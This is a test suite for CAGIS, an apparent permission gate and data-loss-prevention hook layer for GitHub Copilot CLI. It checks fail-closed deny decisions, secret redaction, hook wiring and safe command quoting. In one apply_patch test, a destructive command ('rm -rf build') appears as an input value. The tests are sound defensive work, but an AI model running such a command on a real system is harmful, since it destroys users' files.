test("render(approval): ask is Copilot's interactive ask (exit 0); deny-only degrade turns it into an enforced deny", () => {
  const r = rendered("ask", "server: ask");
  assert.deepEqual(r, { stdout: JSON.stringify({ permissionDecision: "ask", permissionDecisionReason: "server: ask" }), stderr: "", exitCode: 0 });
  assert.doesNotMatch(r.stdout, /real-value/);
  const denyOnly = rendered("ask", "server: ask", { ask: false, updatedInput: false });
  assert.equal(denyOnly.exitCode, 2);
  assert.equal(JSON.parse(denyOnly.stdout).permissionDecisionReason, "server: ask" + DENY_ONLY_SUFFIX);
  assert.ok(JSON.parse(copilot.render("approval", { decision: "ask" }).stdout).permissionDecisionReason.trim());
});

// Whether the call was readable travels from parse to render ON THE EVENT: the core passes the NormalizedEvent it
// parsed as render's third argument — never inferred from the reason text (which the server or the core wrote),
// and never carried in module state from one call to the next.
test("parse → render(…, ev): toolArgs / an apply_patch CAGIS cannot read are DENIED whatever the decision (allow, ask)", () => {
  const caps = copilot.caps.approval;
  const go = (payload, decision, reason = `server: ${decision}`) => copilot.render("approval", degradeApproval({ decision, reason }, caps), copilot.parse("approval", payload));
  const verdict = (r) => JSON.parse(r.stdout).permissionDecision;
  for (const decision of ["ask", "allow"]) {
    const r = go(fixture("pre-tool-use-garbage-args"), decision);
    assert.equal(r.exitCode, 2, decision);
    const o = JSON.parse(r.stdout);
    assert.equal(o.permissionDecision, "deny", decision);
    assert.match(o.permissionDecisionReason, /could not read the arguments of "bash" \(toolArgs is not valid JSON\)/);
    assert.equal(r.stderr, o.permissionDecisionReason + "\n");
  }
  assert.equal(JSON.parse(go(fixture("pre-tool-use-garbage-args"), "deny").stdout).permissionDecisionReason, "server: deny", "a deny keeps its own reason");
  assert.equal(go(fixture("pre-tool-use-odd-types"), "ask").exitCode, 2, "toolArgs that is not an object");
  for (const toolArgs of ["rm -rf build", ["*** Add File: x"], 42, "*** Begin Patch\n*** Add file: x\n*** End Patch"]) {
    const r = go({ ...fixture("pre-tool-use-apply-patch"), toolArgs }, "ask");
    assert.equal(r.exitCode, 2, JSON.stringify(toolArgs));
    assert.match(JSON.parse(r.stdout).permissionDecisionReason, /apply_patch/);
  }
  // A call CAGIS reads but cannot fully interpret stays a (never auto-allowed) ask: an ambiguous MCP name, no command.
  for (const n of ["pre-tool-use-mcp-ambiguous", "pre-tool-use-missing-fields"]) assert.equal(verdict(go(fixture(n), "ask")), "ask", n);
  assert.equal(verdict(go(fixture("pre-tool-use-apply-patch"), "ask")), "ask", "a readable patch");
  // The event decides, not the order of calls: an unreadable parse does not leak into another call's render.
  const garbage = copilot.parse("approval", fixture("pre-tool-use-garbage-args"));
  const clean = copilot.parse("approval", fixture("pre-tool-use-bash"));
  const ask = degradeApproval({ decision: "ask", reason: "r" }, caps);
  assert.equal(verdict(copilot.render("approval", ask, clean)), "ask", "a readable call after an unreadable parse");
  assert.equal(verdict(copilot.render("approval", ask)), "ask", "no event: the decision as given");
  assert.equal(verdict(copilot.render("approval", ask, garbage)), "deny", "its own event, rendered later");
  assert.equal(verdict(copilot.render("approval", ask, garbage)), "deny", "and again — nothing is consumed");
  assert.equal(verdict(copilot.render("approval", ask, { ...garbage })), "deny", "a copy of the event (the core may spread it) keeps it");
  const blank = copilot.render("approval", ask, { ...garbage, parseProblem: "" });
  assert.equal(verdict(blank), "deny", "an unreadable call whose problem text was lost is still a deny");
  assert.match(JSON.parse(blank.stdout).permissionDecisionReason, /could not read this call's arguments/);
  assert.equal(verdict(copilot.render("approval", ask, { ...clean, parseProblem: garbage.parseProblem })), "ask", "a parseProblem alone (e.g. the core's) is an ask, not this deny");
  // No text inference: an ask that merely SAYS the arguments were unreadable stays an ask.
  const said = `CAGIS: ${copilot.toCanonical("bash", "{oops").problem} — approve only if you expect it.`;
  assert.equal(verdict(copilot.render("approval", degradeApproval({ decision: "ask", reason: said }, caps), clean)), "ask");
});

// str_replace_editor is a read only for command "view"; without a command it is an Edit CAGIS cannot read. That is
// why it is NOT in caps.approval.readOnly (the gate's no-policy-call fast path keys on the raw name alone).
test("str_replace_editor: view is a Read, no command is a flagged Edit — so the raw name is never declared read-only", () => {
  assert.deepEqual(copilot.toCanonical("str_replace_editor", { command: "view", path: "/w/a" }), { toolName: "Read", toolInput: { file_path: "/w/a" } });
  const none = copilot.toCanonical("str_replace_editor", { path: "/w/a" });
  assert.equal(none.toolName, "Edit");
  assert.match(none.problem, /^str_replace_editor command "\(none\)" is not one CAGIS can read$/);
  assert.ok(!copilot.caps.approval.readOnly.includes("str_replace_editor"));
});

test("render(approval): Copilot's users are never told to confirm in Claude Code (the core's default ask wording)", () => {
  const core = "CAGIS: explicit approval required — confirm in Claude Code.";
  const ask = copilot.render("approval", degradeApproval({ decision: "ask", reason: core }, copilot.caps.approval));
  assert.equal(JSON.parse(ask.stdout).permissionDecisionReason, "CAGIS: explicit approval required — confirm in GitHub Copilot.");
  const denyOnly = copilot.render("approval", degradeApproval({ decision: "ask", reason: core }, { ask: false, updatedInput: false }));
  assert.doesNotMatch(JSON.parse(denyOnly.stdout).permissionDecisionReason + denyOnly.stderr, /Claude Code/);
});

test("render(approval): anything that is not allow / ask fails CLOSED (deny + exit 2)", () => {
  for (const result of [{ decision: "maybe" }, { decision: "ALLOW" }, {}, null, undefined, "allow", { decision: ["allow"] }]) {
    const r = copilot.render("approval", result);
    assert.equal(r.exitCode, 2, JSON.stringify(result));
    assert.equal(JSON.parse(r.stdout).permissionDecision, "deny");
  }
});

test("render(prompt): a block REPLACES the model-facing prompt with a non-empty notice; no block → no output", () => {
  const r = copilot.render("prompt", { block: true, reason: "CAGIS DLP blocked this prompt — it contains aws_access_key." });
  assert.equal(r.exitCode, 0);
  const o = JSON.parse(r.stdout);
  assert.deepEqual(Object.keys(o), ["modifiedTransformedPrompt"]);
  assert.match(o.modifiedTransformedPrompt, /CAGIS DLP blocked this prompt/);
  assert.match(o.modifiedTransformedPrompt, /withheld/);
  assert.ok(JSON.parse(copilot.render("prompt", { block: true, reason: "" }).stdout).modifiedTransformedPrompt.trim(), "never the empty string Copilot rejects");
  for (const res of [{ block: false, reason: "x" }, {}, null]) assert.deepEqual(copilot.render("prompt", res), { stdout: "", stderr: "", exitCode: 0 });
});

test("render(output): redacted text → modifiedResult (success); notice → additionalContext; nothing → no output", () => {
  const r = copilot.render("output", { redactedText: "PORT=3000\nKEY=CGS_<token>", notice: "CAGIS DLP removed a secret." });
  assert.deepEqual(JSON.parse(r.stdout), { modifiedResult: { resultType: "success", textResultForLlm: "PORT=3000\nKEY=CGS_<token>" }, additionalContext: "CAGIS DLP removed a secret." });
  assert.equal(r.exitCode, 0);
  assert.deepEqual(JSON.parse(copilot.render("output", { redactedText: "  ", notice: null }).stdout), { modifiedResult: { resultType: "success", textResultForLlm: "[CAGIS DLP: tool output withheld]" } });
  assert.deepEqual(JSON.parse(copilot.render("output", { redactedText: null, notice: "injected instructions" }).stdout), { additionalContext: "injected instructions" });
  assert.deepEqual(copilot.render("output", { redactedText: null, notice: null }), { stdout: "", stderr: "", exitCode: 0 });
});

test("render: capture and the observe-only hooks are a pass-through (empty stdout = no decision)", () => {
  for (const hook of ["capture", "usage", "inventory", "session-end", "forensic", "nonsense"]) {
    assert.deepEqual(copilot.render(hook, { decision: "deny", reason: "x" }), { stdout: "", stderr: "", exitCode: 0 }, hook);
  }
});

// ---- wirePlan / commands ---------------------------------------------------------------------------

test("wirePlan: the gate in its OWN file (cagis-gate.json: preToolUse only), the best-effort hooks in cagis.json", () => {
  const plan = copilot.wirePlan({ command: (h) => `cagis hook ${h} --agent copilot`, platform: "linux" });
  assert.deepEqual(plan.files, [{ path: "~/.copilot/hooks/cagis-gate.json", kind: "json" }, { path: "~/.copilot/hooks/cagis.json", kind: "json" }]);
  const byFile = copilotFilePlans((h) => `cagis hook ${h} --agent copilot`, "linux");
  assert.deepEqual(Object.keys(byFile), ["gate", "hooks"]);
  assert.deepEqual(Object.keys(byFile.gate), ["preToolUse"], "nothing optional shares the gate's file");
  assert.deepEqual(byFile.gate.preToolUse, plan.hooks.preToolUse);
  assert.deepEqual(Object.keys(byFile.hooks), ["sessionStart", "userPromptTransformed", "postToolUse", "sessionEnd"]);
  assert.doesNotMatch(JSON.stringify(byFile.hooks), /hook approval/);
});

test("wirePlan: the gate on preToolUse (60 s, mutating set + MCP), prompt / output / usage / inventory / session-end", () => {
  const plan = copilot.wirePlan({ command: (h) => `cagis hook ${h} --agent copilot`, platform: "linux" });
  assert.deepEqual(Object.keys(plan.hooks), ["sessionStart", "userPromptTransformed", "preToolUse", "postToolUse", "sessionEnd"]);
  assert.deepEqual(plan.hooks.preToolUse, [{ type: "command", matcher: COPILOT_MATCHERS.approval, bash: "cagis hook approval --agent copilot", timeoutSec: 60 }]);
  assert.deepEqual(plan.hooks.postToolUse.map((e) => [e.bash, e.matcher, e.timeoutSec]), [["cagis hook output --agent copilot", COPILOT_MATCHERS.output, 30], ["cagis hook usage --agent copilot", COPILOT_MATCHERS.usage, 10]]);
  assert.deepEqual(plan.hooks.userPromptTransformed, [{ type: "command", bash: "cagis hook prompt --agent copilot", timeoutSec: 30 }]);
  assert.deepEqual(plan.hooks.sessionStart, [{ type: "command", bash: "cagis hook inventory --agent copilot", timeoutSec: 15 }]);
  assert.equal(copilot.wirePlan({ command: (h) => h, platform: "win32" }).hooks.preToolUse[0].powershell, "approval", "Windows entries use the powershell field");
  assert.deepEqual(plan.hooks.sessionEnd, [{ type: "command", bash: "cagis hook session-end --agent copilot", timeoutSec: 10 }]);
});

test("matchers (Copilot anchors them as ^(?:…)$): the gate covers every mutating tool and MCP, and not the read-only ones", () => {
  const re = (m) => new RegExp(`^(?:${m})$`);
  const gate = re(COPILOT_MATCHERS.approval);
  for (const t of ["bash", "powershell", "write_bash", "write_powershell", "create", "edit", "str_replace_editor", "apply_patch", "web_fetch", "task", "filesystem-write_file", "github-mcp-server-get_file_contents", "github-mcp-server/create_pull_request", "mcp__s__t"]) assert.ok(gate.test(t), t);
  for (const t of ["view", "glob", "grep", "rg", "web_search", "read_bash", "list_bash", "ask_user", "update_todo", "bashful", "xcreate"]) assert.ok(!gate.test(t), t);
  const out = re(COPILOT_MATCHERS.output);
  // Every tool that returns file or command content — str_replace_editor's view reads a file like view does.
  for (const t of ["bash", "view", "str_replace_editor", "read_bash", "web_fetch", "grep", "task", "filesystem-read_file"]) assert.ok(out.test(t), t);
  const usage = re(COPILOT_MATCHERS.usage);
  for (const t of ["task", "skill", "filesystem-read_file"]) assert.ok(usage.test(t), t);
  assert.ok(!usage.test("bash"));
});

test("commands: absolute runtime + --agent copilot, POSIX-quoted (bash) / call operator + double quotes (PowerShell)", () => {
  assert.equal(copilotCommand("approval", { cliDir: "/h/.cagis/cli", nodePath: "/usr/local/bin/node", platform: "linux" }), "'/usr/local/bin/node' '/h/.cagis/cli/cagis-bin.mjs' hook approval --agent copilot");
  assert.equal(copilotCommand("approval", { binaryPath: "/opt/cagis bin/cagis", platform: "darwin" }), "'/opt/cagis bin/cagis' hook approval --agent copilot");
  assert.equal(copilotCommand("output", { cliDir: "C:\\Users\\me\\.cagis\\cli", nodePath: "C:\\Program Files\\nodejs\\node.exe", platform: "win32" }), '& "C:\\Program Files\\nodejs\\node.exe" "C:\\Users\\me\\.cagis\\cli\\cagis-bin.mjs" hook output --agent copilot');
  assert.throws(() => copilotCommand("approval", { binaryPath: "C:\\$x\\cagis.exe", platform: "win32" }), /PowerShell/);
  const win = copilotHookPlan((h) => copilotCommand(h, { binaryPath: "C:\\cagis\\cagis.exe", platform: "win32" }), "win32");
  assert.deepEqual(win.preToolUse[0], { type: "command", matcher: COPILOT_MATCHERS.approval, powershell: '& "C:\\cagis\\cagis.exe" hook approval --agent copilot', timeoutSec: 60 });
});

// PowerShell reads the typographic double quotes U+201C, U+201D and U+201E as double quotes (language spec,
// double-quote-character): one in a path ends the "…" string early, so C:\Users\O<U+201C>Brien\... would run something
// else (or nothing) and the gate would not start. Such a path is refused like "$" and "`"; single quotes of either
// kind are literal inside "…", and POSIX single-quoting is unaffected.
test("commands: a Windows path with a typographic double quote (U+201C, U+201D, U+201E) is refused; typographic single quotes are fine", () => {
  for (const q of ["\u201c", "\u201d", "\u201e"]) {
    const user = `O${q}Brien`;
    for (const opts of [
      { cliDir: `C:\\Users\\${user}\\.cagis\\cli`, nodePath: "C:\\node\\node.exe" },
      { cliDir: "C:\\cagis\\cli", nodePath: `C:\\Users\\${user}\\node.exe` },
      { binaryPath: `C:\\Users\\${user}\\cagis.exe` },
    ]) {
      assert.throws(() => copilotCommand("approval", { ...opts, platform: "win32" }), (e) => e instanceof TypeError && /PowerShell/.test(e.message) && e.message.includes(`U+${q.codePointAt(0).toString(16).toUpperCase()}`), JSON.stringify(opts));
    }
    assert.equal(copilotCommand("approval", { binaryPath: `/home/${user}/cagis`, platform: "linux" }), `'/home/${user}/cagis' hook approval --agent copilot`);
  }
  for (const user of ["O\u2018Brien", "O\u2019Brien", "O\u201aBrien", "O\u201bBrien", "O'Brien"]) {
    assert.equal(copilotCommand("usage", { binaryPath: `C:\\Users\\${user}\\cagis.exe`, platform: "win32" }), `& "C:\\Users\\${user}\\cagis.exe" hook usage --agent copilot`);
  }
});

test("copilotPaths: ~/.copilot by default, $COPILOT_HOME when set (blank ignored)", () => {
  assert.deepEqual(copilotPaths({ home: "/h", env: {}, platform: "linux" }), { dir: "/h/.copilot", hooksDir: "/h/.copilot/hooks", gateFile: "/h/.copilot/hooks/cagis-gate.json", file: "/h/.copilot/hooks/cagis.json", settings: "/h/.copilot/settings.json", config: "/h/.copilot/config.json" });
  assert.equal(copilotPaths({ home: "/h", env: { COPILOT_HOME: "/data/cp" }, platform: "linux" }).file, "/data/cp/hooks/cagis.json");
  assert.equal(copilotPaths({ home: "/h", env: { COPILOT_HOME: "/data/cp" }, platform: "linux" }).gateFile, "/data/cp/hooks/cagis-gate.json");
  assert.equal(copilotPaths({ home: "/h", env: { COPILOT_HOME: "  " }, platform: "linux" }).dir, "/h/.copilot");
  assert.equal(copilotPaths({ home: "C:\\Users\\me", env: {}, platform: "win32" }).file, "C:\\Users\\me\\.copilot\\hooks\\cagis.json");
});

test("copilotFileProblems: what makes Copilot reject a whole hooks file", () => {
  assert.deepEqual(copilotFileProblems({ version: 1, hooks: { preToolUse: [] } }), []);
  assert.deepEqual(copilotFileProblems({}), []);
  assert.match(copilotFileProblems([]).join(), /JSON object/);
  assert.match(copilotFileProblems({ version: 2 }).join(), /"version" must be 1/);
  assert.match(copilotFileProblems({ version: 1, hooks: [] }).join(), /"hooks" must be an object/);
  assert.match(copilotFileProblems({ version: 1, hooks: { preToolUse: {} } }).join(), /preToolUse must be an array/);
});

test("mergeCopilotHooks: replaces CAGIS entries in place, keeps the user's entries / events / keys, adds version 1", () => {
  const before = {
    "x-owner": "me",
    hooks: {
      preToolUse: [{ type: "command", bash: "./mine.sh" }, { type: "command", bash: "cagis hook approval" }, { type: "command", bash: "./after.sh" }],
      postToolUseFailure: [{ type: "command", bash: "cagis hook output --agent copilot" }],
      notification: [{ type: "command", bash: "./notify.sh" }],
      odd: [null, 7],
    },
  };
  const out = mergeCopilotHooks(before, PLAN);
  assert.deepEqual(Object.keys(out), ["version", "x-owner", "hooks"]);
  assert.equal(out.version, 1);
  assert.deepEqual(out.hooks.preToolUse, [{ type: "command", bash: "./mine.sh" }, ...PLAN.preToolUse, { type: "command", bash: "./after.sh" }], "ours takes the old CAGIS entry's place");
  assert.equal("postToolUseFailure" in out.hooks, false, "an event only CAGIS used is dropped");
  assert.deepEqual(out.hooks.notification, before.hooks.notification);
  assert.deepEqual(out.hooks.odd, [null, 7]);
  assert.deepEqual(out.hooks.postToolUse, PLAN.postToolUse);
  assert.deepEqual(before.hooks.preToolUse.length, 3, "the input is not mutated");
});

// ---- wire ------------------------------------------------------------------------------------------

test("wire: Copilot not installed → CAGIS_AGENT_NOT_INSTALLED, and ~/.copilot is NOT created", () => {
  withHome((home, managedDir) => {
    assert.throws(() => copilot.wire(ctx(home, managedDir)), (e) => e.code === "CAGIS_AGENT_NOT_INSTALLED" && /not found/.test(e.message));
    assert.equal(existsSync(join(home, ".copilot")), false);
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true }); // an empty dir (or only hooks/) is not an install
    assert.throws(() => copilot.wire(ctx(home, managedDir)), (e) => e.code === "CAGIS_AGENT_NOT_INSTALLED");
    assert.deepEqual(readdirSync(join(home, ".copilot", "hooks")), []);
  });
});

test("wire: fresh install writes cagis-gate.json (the gate alone) and cagis.json (the rest) — version 1, 0600 — and says what is gated", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    const r = copilot.wire(ctx(home, managedDir));
    assert.equal(r.changed, true);
    assert.deepEqual(r.files, [gateFile(home), hooksFile(home)]);
    assert.equal(r.backup, null, "nothing to back up");
    assert.deepEqual(r.backups, []);
    assert.deepEqual(readJson(gateFile(home)), { version: 1, hooks: { preToolUse: GATE_ENTRIES } });
    assert.deepEqual(readJson(hooksFile(home)), { version: 1, hooks: REST_PLAN });
    for (const f of [gateFile(home), hooksFile(home)]) assert.equal(statSync(f).mode & 0o777, 0o600, f);
    assert.equal(r.command, cmd("approval"));
    assert.equal(r.gatePath, gateFile(home));
    assert.equal(r.hooksPath, hooksFile(home));
    assert.match(r.summary, /gate/);
    assert.match(r.summary, /MCP/);
    assert.ok(r.nextSteps.some((s) => /[Rr]estart/.test(s)));
    assert.ok(r.nextSteps.some((s) => /policy\.d/.test(s)));
    assert.deepEqual(r.warnings, []);
    assert.deepEqual(readdirSync(join(home, ".copilot", "hooks")).sort(), ["cagis-gate.json", "cagis.json"], "no temp file left behind");
  });
});

test("wire: idempotent — a second run leaves both files byte-identical and reports changed:false", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    copilot.wire(ctx(home, managedDir));
    const first = [readFileSync(gateFile(home), "utf8"), readFileSync(hooksFile(home), "utf8")];
    const r = copilot.wire(ctx(home, managedDir));
    assert.equal(r.changed, false);
    assert.deepEqual([readFileSync(gateFile(home), "utf8"), readFileSync(hooksFile(home), "utf8")], first);
  });
});

test("wire: a re-wire under another node keeps the node already wired (no versioned-node churn)", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    copilot.wire(ctx(home, managedDir));
    const first = [readFileSync(gateFile(home), "utf8"), readFileSync(hooksFile(home), "utf8")];
    const r = copilot.wire(ctx(home, managedDir, { nodePath: "/nonexistent/node-99/bin/node" }));
    assert.equal(r.changed, false);
    assert.deepEqual([readFileSync(gateFile(home), "utf8"), readFileSync(hooksFile(home), "utf8")], first);
    // Only the best-effort file left (the gate file deleted by hand): its node is still the one kept.
    rmSync(gateFile(home));
    copilot.wire(ctx(home, managedDir, { nodePath: "/nonexistent/node-99/bin/node" }));
    assert.equal(readFileSync(gateFile(home), "utf8"), first[0]);
  });
});

test("wire: merges into an existing cagis.json — the user's entries and keys survive, an old CAGIS gate there MOVES to cagis-gate.json, backup once", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    const original = { version: 1, "x-owner": "me", hooks: {
      preToolUse: [{ type: "command", bash: "./mine.sh", timeoutSec: 5 }, { type: "command", bash: 'node "$HOME/.cagis/cli/cagis-bin.mjs" hook approval', env: { CAGIS_SOURCE: "copilot" }, timeoutSec: 60 }],
      postToolUse: [{ type: "command", bash: "cagis hook output --agent copilot" }, { type: "command", bash: "./audit.sh" }],
      notification: [{ type: "command", bash: "./notify.sh" }],
    } };
    const originalText = JSON.stringify(original, null, 2);
    writeFileSync(hooksFile(home), originalText);
    const r = copilot.wire(ctx(home, managedDir));
    assert.equal(r.changed, true);
    const after = readJson(hooksFile(home));
    assert.equal(after["x-owner"], "me");
    assert.deepEqual(after.hooks.preToolUse, [original.hooks.preToolUse[0]], "the user's own preToolUse hook stays; the old CAGIS gate is gone from this file");
    assert.deepEqual(after.hooks.postToolUse, [...REST_PLAN.postToolUse, { type: "command", bash: "./audit.sh" }], "ours takes the old CAGIS entry's place");
    assert.deepEqual(after.hooks.notification, original.hooks.notification);
    assert.deepEqual(readJson(gateFile(home)), { version: 1, hooks: { preToolUse: GATE_ENTRIES } });
    assert.equal(r.backup, hooksFile(home) + ".pre-cagis.bak");
    assert.deepEqual(r.backups, [hooksFile(home) + ".pre-cagis.bak"]);
    assert.equal(readFileSync(r.backup, "utf8"), originalText);
    // Backup ONCE: a later change does not overwrite the original backup.
    const edited = readJson(hooksFile(home));
    edited.hooks.preToolUse.push({ type: "command", bash: "./later.sh" });
    writeFileSync(hooksFile(home), JSON.stringify(edited));
    copilot.wire(ctx(home, managedDir));
    assert.equal(readFileSync(r.backup, "utf8"), originalText);
    assert.deepEqual(readJson(hooksFile(home)).hooks.preToolUse.at(-1), { type: "command", bash: "./later.sh" });
  });
});

test("wire: merges into an existing cagis-gate.json too (the user's keys / entries stay; backed up once)", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    const original = { version: 1, "x-note": "keep", hooks: { preToolUse: [{ type: "command", bash: "./first.sh" }, { type: "command", bash: "cagis hook approval --agent copilot", timeoutSec: 5 }] } };
    writeFileSync(gateFile(home), JSON.stringify(original));
    const r = copilot.wire(ctx(home, managedDir));
    assert.deepEqual(readJson(gateFile(home)), { version: 1, "x-note": "keep", hooks: { preToolUse: [original.hooks.preToolUse[0], ...GATE_ENTRIES] } });
    assert.deepEqual(r.backups, [gateFile(home) + ".pre-cagis.bak"]);
    assert.equal(readFileSync(gateFile(home) + ".pre-cagis.bak", "utf8"), JSON.stringify(original));
  });
});

test("wire: refuses (BOTH files untouched, no backup) when either existing file is one Copilot would reject", () => {
  const bad = [["{not json", /not valid JSON/], ['{"version":2,"hooks":{}}', /"version" must be 1/], ['{"version":1,"hooks":{"preToolUse":{}}}', /preToolUse must be an array/], ["[]", /JSON object/]];
  for (const target of [gateFile, hooksFile]) {
    for (const [text, re] of bad) {
      withHome((home, managedDir) => {
        installCopilot(home);
        mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
        writeFileSync(target(home), text);
        assert.throws(() => copilot.wire(ctx(home, managedDir)), (e) => re.test(e.message) && /left untouched/.test(e.message) && e.message.includes(target(home)), text);
        assert.equal(readFileSync(target(home), "utf8"), text);
        assert.deepEqual(readdirSync(join(home, ".copilot", "hooks")), [target(home).split("/").pop()], "the other file is not written either, no backup");
      });
    }
  }
});

test("wire: an empty / BOM-prefixed file is accepted; a hooks path that is a directory is a clear error (nothing written)", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    writeFileSync(hooksFile(home), "  \n");
    writeFileSync(gateFile(home), "");
    copilot.wire(ctx(home, managedDir));
    assert.deepEqual(readJson(hooksFile(home)).hooks, REST_PLAN);
    assert.deepEqual(readJson(gateFile(home)).hooks, { preToolUse: GATE_ENTRIES });
    writeFileSync(hooksFile(home), "\uFEFF" + JSON.stringify({ version: 1, hooks: {} }));
    assert.equal(copilot.wire(ctx(home, managedDir)).changed, true);
  });
  withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(hooksFile(home), { recursive: true });
    assert.throws(() => copilot.wire(ctx(home, managedDir)), /cannot read .*cagis\.json.*left untouched/);
    assert.equal(existsSync(gateFile(home)), false, "validated before anything is written");
  });
});

test("wire: installed by the `copilot` binary on PATH alone; $COPILOT_HOME is honoured", () => {
  withHome((home, managedDir) => {
    const bin = join(home, "bin");
    mkdirSync(bin);
    writeFileSync(join(bin, "copilot"), "#!/bin/sh\n");
    chmodSync(join(bin, "copilot"), 0o755);
    const r = copilot.wire(ctx(home, managedDir, { env: { PATH: bin } }));
    assert.deepEqual(r.files, [gateFile(home), hooksFile(home)]);
    const ch = join(home, "custom-copilot-home");
    installCopilot(home, ch);
    const r2 = copilot.wire(ctx(home, managedDir, { env: { PATH: "", COPILOT_HOME: ch } }));
    assert.deepEqual(r2.files, [join(ch, "hooks", "cagis-gate.json"), join(ch, "hooks", "cagis.json")]);
    assert.ok(existsSync(join(ch, "hooks", "cagis-gate.json")));
  });
});

test("wire: binary mode writes the binary path (no node)", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    const r = copilot.wire(ctx(home, managedDir, { binaryPath: "/opt/cagis/cagis" }));
    assert.equal(readJson(gateFile(home)).hooks.preToolUse[0].bash, "'/opt/cagis/cagis' hook approval --agent copilot");
    assert.equal(r.commands.prompt, "'/opt/cagis/cagis' hook prompt --agent copilot");
  });
});

test("wire: warns (never silently) when something would keep the CAGIS hooks from running", () => {
  withHome((home, managedDir) => {
    const dir = installCopilot(home);
    mkdirSync(join(dir, "hooks"), { recursive: true });
    writeFileSync(gateFile(home), JSON.stringify({ version: 1, disableAllHooks: true, hooks: {} }));
    writeFileSync(hooksFile(home), JSON.stringify({ version: 1, disableAllHooks: true, hooks: {} }));
    writeFileSync(join(dir, "hooks", "team.json"), JSON.stringify({ version: 1, hooks: { preToolUse: [{ type: "command", bash: "cagis hook approval --agent copilot" }] } }));
    writeFileSync(join(dir, "hooks", "broken.json"), "{");
    writeFileSync(join(dir, "settings.json"), JSON.stringify({ disableAllHooks: true }));
    mkdirSync(managedDir, { recursive: true });
    writeFileSync(join(managedDir, "managed-settings.json"), JSON.stringify({ allowManagedHooksOnly: true, strictPluginOnlyCustomization: ["hooks"] }));
    const r = copilot.wire(ctx(home, managedDir));
    const w = r.warnings.join("\n");
    assert.match(w, /cagis-gate\.json sets "disableAllHooks".*the CAGIS gate/);
    assert.match(w, /cagis\.json sets "disableAllHooks".*DLP/);
    assert.match(w, /team\.json.*CAGIS/);
    assert.match(w, /settings\.json.*disableAllHooks/);
    assert.match(w, /allowManagedHooksOnly/);
    assert.match(w, /strictPluginOnlyCustomization/);
    assert.equal(readJson(gateFile(home)).disableAllHooks, true, "the user's switch is reported, not flipped");
  });
  withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(managedDir, { recursive: true });
    writeFileSync(join(managedDir, "com.github.copilot.plist"), "bplist00\u00d1allowManagedHooksOnly\u0009");
    assert.match(copilot.wire(ctx(home, managedDir)).warnings.join("\n"), /com\.github\.copilot\.plist.*cannot read/);
  });
});

// ---- unwire ----------------------------------------------------------------------------------------

test("unwire: removes only CAGIS entries (any form) from BOTH files, keeps the user's; idempotent; never creates a file", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    writeFileSync(hooksFile(home), JSON.stringify({ version: 1, "x-owner": "me", hooks: { preToolUse: [{ type: "command", bash: "./mine.sh" }] } }));
    copilot.wire(ctx(home, managedDir));
    // A value Copilot would reject is still left exactly as it is (unwire removes, it does not judge).
    const wired = readJson(hooksFile(home));
    wired.hooks.weird = "not-an-array";
    writeFileSync(hooksFile(home), JSON.stringify(wired));
    const r = copilot.unwire({ home, env: NO_PATH, platform: "linux" });
    assert.equal(r.changed, true);
    assert.equal(r.removed, 6, "the gate + inventory, prompt, output, usage, session-end");
    assert.deepEqual(r.files, [gateFile(home), hooksFile(home)]);
    assert.equal(existsSync(gateFile(home)), false, "CAGIS's own gate file, left with nothing in it, is removed");
    assert.equal(existsSync(gateFile(home) + ".pre-cagis.bak"), false, "…and not backed up: only CAGIS wrote it");
    assert.deepEqual(readJson(hooksFile(home)), { version: 1, "x-owner": "me", hooks: { preToolUse: [{ type: "command", bash: "./mine.sh" }], weird: "not-an-array" } });
    const again = copilot.unwire({ home, env: NO_PATH, platform: "linux" });
    assert.deepEqual([again.changed, again.removed, again.files], [false, 0, []]);
  });
  withHome((home) => {
    const r = copilot.unwire({ home, env: NO_PATH, platform: "linux" });
    assert.deepEqual([r.changed, r.removed, r.files], [false, 0, []]);
    assert.equal(existsSync(join(home, ".copilot")), false);
  });
  withHome((home) => { // only an old single-file wiring (the gate still in cagis.json): it is removed too
    // The gate entry exactly as CAGIS writes it (matcher + timeoutSec): a file is skipped for backup only when every
    // entry is one CAGIS writes (a bare hand-made entry is the user's and is backed up — see the test below).
    mkdirSync(join(home, ".copilot", "hooks"), { recursive: true });
    writeFileSync(hooksFile(home), JSON.stringify({ version: 1, hooks: { preToolUse: copilotFilePlans(cmd, "linux").gate.preToolUse } }));
    const r = copilot.unwire({ home, env: NO_PATH, platform: "linux" });
    assert.deepEqual([r.removed, r.files], [1, [hooksFile(home)]]);
    assert.equal(existsSync(gateFile(home)), false);
    assert.deepEqual(readdirSync(join(home, ".copilot", "hooks")), [], "emptied, so removed; no backup of a CAGIS-only file");
  });
});

// cagis-gate.json and cagis.json are CAGIS's own files. Unwire used to rewrite them as {"version":1,"hooks":{}} and back
// each up first, leaving four CAGIS files where the user had none. A file unwire leaves with no hooks is removed, and a
// file holding only CAGIS entries is never backed up (wire or unwire): nothing of the user's is in it.
test("wire + unwire round trip: ~/.copilot/hooks is byte-identical to before (no emptied CAGIS files, no backups of them)", () => {
  withHome((home, managedDir) => {
    installCopilot(home);
    const dir = join(home, ".copilot", "hooks");
    mkdirSync(dir, { recursive: true });
    writeFileSync(join(dir, "mine.json"), '{"version":1,"hooks":{"sessionStart":[{"type":"command","bash":"./hi.sh"}]}}');
    const snapshot = () => Object.fromEntries(readdirSync(dir).sort().map((f) => [f, readFileSync(join(dir, f), "utf8")]));
    const before = snapshot();
    copilot.wire(ctx(home, managedDir));
    // A re-wire that changes the command (another cli dir) does not back up a file only CAGIS wrote.
    const again = copilot.wire(ctx(home, managedDir, { cliDir: join(home, "other-cli") }));
    assert.deepEqual([again.changed, again.backups, again.backup], [true, [], null]);
    const r = copilot.unwire({ home, env: NO_PATH, platform: "linux" });
